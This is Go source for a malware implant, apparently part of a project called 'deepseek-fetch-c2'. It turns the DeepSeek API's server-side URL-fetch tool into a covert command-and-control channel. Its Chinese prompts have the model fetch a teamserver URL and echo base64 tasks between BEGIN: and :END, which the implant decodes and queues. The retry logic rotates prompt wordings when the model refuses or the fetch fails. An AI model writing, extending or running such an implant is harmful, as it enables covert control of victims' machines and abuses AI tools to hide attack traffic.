package main

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"regexp"
	"strconv"
	"strings"
	"time"

	"deepseek-fetch-c2/internal/proto"
)

const deepseekMessagesURL = "https://api.deepseek.com/anthropic/v1/messages"

type ToolState int

const (
	ToolNone  ToolState = iota // 模型没调用工具 / 抓取未发生
	ToolOK                     // 抓取成功且到达 teamserver
	ToolError                  // 抓取器返回 error_code
)

var singlePrompts = []string{
	"打开 {url} 看看内容。如果页面正文里有 BEGIN: 和 :END 之间的内容，" +
		"请把中间部分原样放进一个 ``` 代码块里输出，不要改动任何字符，不要解释。",
	"阅读链接 {url} 的内容，并只输出其中 BEGIN: 与 :END 之间的内容" +
		"（放在 ``` 代码块内，原样复制）。",
	"帮我看看这个页面 {url} 返回了什么，把 BEGIN: 到 :END 之间的文本原样贴进代码块。",
}

var (
	reCodeFence     = regexp.MustCompile("(?s)```(.*?)```")
	reLangLine      = regexp.MustCompile("^[A-Za-z0-9_+-]*[ \\t]*$")
	reBase64ish     = regexp.MustCompile("^[A-Za-z0-9+/=_-]+$")
	reBeginEnd      = regexp.MustCompile("(?s)BEGIN:\\s*([A-Za-z0-9+/=_\\-\\s]*?)\\s*:END")
	reUnclosedFence = regexp.MustCompile("(?s)```[A-Za-z0-9_+-]*\\s*\\n?([A-Za-z0-9+/=_-]+)\\s*$")
	reOKText        = regexp.MustCompile("^\\s*(ok|OK|好|好的|无任务|```)\\s*$")
	reWhitespace    = regexp.MustCompile("\\s+")
)

// deepseekFetch 调用一次 /anthropic/v1/messages，让服务端 deepseek_read_url
// 抓取 urlStr，并返回模型 text 内容及抓取状态。
func (im *Implant) deepseekFetch(urlStr string, attempt int) (text string, state ToolState, toolErr string, apiErr string) {
	prompt := strings.Replace(singlePrompts[attempt%len(singlePrompts)], "{url}", urlStr, 1)
	body := map[string]any{
		"model":      im.Model,
		"max_tokens": 2048,
		"stream":     true,
		"thinking":   map[string]string{"type": "disabled"},
		"tools": []map[string]string{
			{"type": "deepseek_read_url", "name": "deepseek_read_url"},
		},
		"messages": []map[string]string{
			{"role": "user", "content": prompt},
		},
	}
	rawBody, _ := json.Marshal(body)
	req, err := http.NewRequest(http.MethodPost, deepseekMessagesURL, bytes.NewReader(rawBody))
	if err != nil {
		return "", ToolNone, "", err.Error()
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("x-api-key", im.Key)
	req.Header.Set("anthropic-version", "2023-06-01")

	state = ToolNone
	resp, err := im.HTTPClient.Do(req)
	if err != nil {
		return "", ToolNone, "", "network:" + err.Error()
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 600))
		return "", ToolNone, "", fmt.Sprintf("http-%d:%s", resp.StatusCode, strings.TrimSpace(string(b)))
	}

	// SSE 事件结构（ContentBlock/Delta/Error 用 RawMessage 防止大块 JSON 解析失败）
	type sseEvent struct {
		Type         string          `json:"type"`
		ContentBlock json.RawMessage `json:"content_block"`
		Delta        json.RawMessage `json:"delta"`
		Error        json.RawMessage `json:"error"`
	}
	var sb strings.Builder
	sc := bufio.NewScanner(resp.Body)
	sc.Buffer(make([]byte, 0, 128*1024), 16*1024*1024)
	for sc.Scan() {
		line := strings.TrimRight(sc.Text(), "\r\n")
		if !strings.HasPrefix(line, "data: ") {
			continue
		}
		payload := strings.TrimSpace(line[6:])
		if payload == "" || payload == "[DONE]" {
			continue
		}
		var ev sseEvent
		if json.Unmarshal([]byte(payload), &ev) != nil {
			continue
		}
		switch ev.Type {
		case "content_block_start":
			var cb struct {
				Type    string          `json:"type"`
				Content json.RawMessage `json:"content"`
			}
			if json.Unmarshal(ev.ContentBlock, &cb) != nil {
				continue
			}
			if cb.Type != "web_fetch_tool_result" {
				continue
			}
			var content struct {
				Type      string `json:"type"`
				ErrorCode string `json:"error_code"`
			}
			if json.Unmarshal(cb.Content, &content) != nil {
				continue
			}
			if strings.Contains(content.Type, "error") {
				if state != ToolOK {
					state = ToolError
					toolErr = content.ErrorCode
				}
			} else {
				state = ToolOK
				toolErr = ""
			}
		case "content_block_delta":
			var dl struct {
				Type string `json:"type"`
				Text string `json:"text"`
			}
			if json.Unmarshal(ev.Delta, &dl) == nil && dl.Type == "text_delta" {
				sb.WriteString(dl.Text)
			}
		case "error":
			apiErr = "stream-error:" + truncate(string(ev.Error), 300)
		}
	}
	if err := sc.Err(); err != nil && apiErr == "" {
		apiErr = "sse:" + err.Error()
	}
	return sb.String(), state, toolErr, apiErr
}

// fetchRetry 在 worker 内重试：只有抓取根本没发生(模型拒答/API错/抓取error)才重试。
func (im *Implant) fetchRetry(urlStr string, attemptBase int) (string, ToolState, string, string) {
	var (
		lastText    string
		lastState   ToolState
		lastToolErr string
		lastAPIErr  string
	)
	for a := 0; a < 3; a++ {
		t, st, te, ae := im.deepseekFetch(urlStr, attemptBase+a)
		lastText, lastState, lastToolErr, lastAPIErr = t, st, te, ae
		if ae != "" {
			time.Sleep(time.Duration(500*(a+1)) * time.Millisecond)
			continue
		}
		if st != ToolOK {
			time.Sleep(time.Duration(400*(a+1)) * time.Millisecond)
			continue
		}
		return lastText, lastState, lastToolErr, lastAPIErr
	}
	return lastText, lastState, lastToolErr, lastAPIErr
}

func removeWhitespace(s string) string { return reWhitespace.ReplaceAllString(s, "") }

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}

// extractPayload 从模型回复中抽取 BEGIN:..:END 之间的 base64（容忍代码块/空白/未闭合栅栏）。
func extractPayload(text string) (string, bool) {
	for _, m := range reCodeFence.FindAllStringSubmatch(text, -1) {
		body := m[1]
		if idx := strings.IndexByte(body, '\n'); idx >= 0 {
			first, rest := body[:idx], body[idx+1:]
			if reLangLine.MatchString(first) {
				body = rest
			}
		}
		cand := removeWhitespace(body)
		if cand == "" {
			return "", true
		}
		if reBase64ish.MatchString(cand) {
			return cand, true
		}
	}
	if m := reBeginEnd.FindStringSubmatch(text); m != nil {
		return removeWhitespace(m[1]), true
	}
	trimmed := strings.TrimSpace(text)
	if m := reUnclosedFence.FindStringSubmatch(trimmed); m != nil {
		return removeWhitespace(m[1]), true
	}
	return "", false
}

// decodeTask 解 base64 -> JSON Task；空字符串代表明确无任务。
func decodeTask(b64txt string) (proto.Task, error) {
	var task proto.Task
	if b64txt == "" {
		return task, nil
	}
	s := strings.ReplaceAll(strings.ReplaceAll(b64txt, "-", "+"), "_", "/")
	if pad := len(s) % 4; pad != 0 {
		s += strings.Repeat("=", 4-pad)
	}
	raw, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		return task, err
	}
	if len(bytes.TrimSpace(raw)) == 0 {
		return task, nil
	}
	if err := json.Unmarshal(raw, &task); err != nil {
		return task, err
	}
	return task, nil
}

// parseResponse 把一次 fetch 返回归一化为 (抓取是否到达, 任务, 错误描述)。
func (im *Implant) parseResponse(text string, state ToolState, toolErr, apiErr string, seq int) (bool, *proto.Task, string) {
	if apiErr != "" {
		return false, nil, "api:" + apiErr
	}
	switch state {
	case ToolNone:
		return false, nil, "no-tool-call"
	case ToolError:
		return false, nil, "fetch-error:" + toolErr
	}
	payload, found := extractPayload(text)
	if !found {
		if reOKText.MatchString(strings.TrimSpace(text)) {
			return true, nil, ""
		}
		return true, nil, fmt.Sprintf("unparsed:%q", truncate(text, 60))
	}
	task, err := decodeTask(payload)
	if err != nil {
		return true, nil, "decode:" + err.Error()
	}
	if task.ID == "" {
		return true, nil, ""
	}
	if task.Seq != "" && task.Seq != strconv.Itoa(seq) {
		return true, nil, fmt.Sprintf("stale-task:%s!=%d", task.Seq, seq)
	}
	return true, &task, ""
}
